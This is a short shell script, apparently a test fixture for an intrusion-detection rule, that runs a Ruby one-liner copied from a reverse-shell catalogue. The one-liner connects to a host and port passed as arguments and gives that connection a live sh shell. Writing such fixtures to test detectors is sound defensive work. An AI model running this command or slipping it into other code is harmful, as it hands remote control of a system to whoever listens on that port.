#!/bin/sh
# @file ruby-spawn.sh
# @brief Ruby starts sh with the connection as its three standard descriptors and exits.
# @author Santiago Caicedo
#
# source: revshells.com, Ruby #1
# mode: reverse-tcp
# needs: ruby
# expect: alert
# rule: R1
# severity: critical

exec ruby -rsocket -e 'spawn("sh",[:in,:out,:err]=>TCPSocket.new(ARGV[0],ARGV[1].to_i))' "$1" "$2"
